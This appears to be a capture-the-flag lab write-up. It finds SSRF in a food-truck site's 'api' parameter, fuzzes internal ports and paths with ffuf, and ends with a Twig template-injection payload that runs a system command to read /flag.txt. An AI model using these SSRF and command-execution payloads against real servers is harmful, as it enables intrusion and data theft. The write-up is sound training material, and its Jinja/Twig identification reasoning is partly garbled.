#### Question
The food truck company `Flavor Fusion Express` tasked you to perform a security assessment of its newly launched website, created to enhance customer outreach and streamline online ordering. While the site aims to improve user engagement and brand presence, the company is particularly concerned about potential server-side vulnerabilities that could compromise sensitive business data, order information, or administrative functionality. Your task is to evaluate the backend infrastructure, configuration, and server logic for weaknesses that an attacker could exploit. Try to utilize the various techniques you learned in this module to identify and exploit vulnerabilities found in the web application.


### Solution
Upon visiting the site I see post request which includes the parameter.
```
POST / HTTP/1.1
Host: 154.57.164.82:38263
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.82:38263/
Content-Type: application/x-www-form-urlencoded
Content-Length: 45
Origin: http://154.57.164.82:38263
DNT: 1
Connection: keep-alive

api=http://truckapi.htb/?id%3DFusionExpress01
```

Another
```
POST / HTTP/1.1
Host: 154.57.164.82:38263
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.82:38263/
Content-Type: application/x-www-form-urlencoded
Content-Length: 45
Origin: http://154.57.164.82:38263
DNT: 1
Connection: keep-alive

api=http://truckapi.htb/?id%3DFusionExpress02
```

Another
```
POST / HTTP/1.1
Host: 154.57.164.82:38263
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.82:38263/
Content-Type: application/x-www-form-urlencoded
Content-Length: 45
Origin: http://154.57.164.82:38263
DNT: 1
Connection: keep-alive

api=http://truckapi.htb/?id%3DFusionExpress03
```

%3D means = 


```
api=http://truckapi.htb/?id%3DFusionExpress01

This is returning

{"id": "FusionExpress01", "location": "321 Maple Lane"}
```

This means that the site is dependent on another site for fetching the data. 

SSRF might be possible so I am going to try it.


```
http://127.0.0.1/index.php?id%3DFusionExpress01
```
This worked and I can see the index.php means it is not Blind SSRF and SSRF is present.

Now I will enumerate for more ports.

```
ffuf -w ./seq.txt -u http://154.57.164.82:38263/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "api=http://127.0.0.1:FUZZ?id%3DFusionExpress01" -fr "Failed to connect to"
```
80,3306

But 3306 was not accessible 


```
api=http://truckapi.htb/cat.php?id%3DFusionExpress01
```
Gave me 404 Not Found
I will enumerate for sub directories.

But still nothing 


I tried fuzzing for internal files then.
```
ffuf -w raft-small-words.txt \
-u http://154.57.164.82:38263/index.php \
-X POST \
-H "Content-Type: application/x-www-form-urlencoded" \
-d "api=http://truckapi.htb/FUZZ?id%3DFusionExpress01" \
-fs 277
```
![[Pasted image 20261203042814.png]]


Nothing seems to work so after a while I check
```
api=http://truckapi.htb/?id%3Dtest
```
test is reflected upon the page meaning it is using some engine


${7*7}
{{7*7}} = 49
api=http://truckapi.htb/?id%3D${{7*7}}

 In Jinja, the result will be `7777777`, while in Twig, the result will be `49`.
 {{7*'7'}} gave me 49 so its Twig



```
api=http://truckapi.htb/?id%3D${{['cat${IFS}/flag.txt']|filter('system')}}
```

=====================================
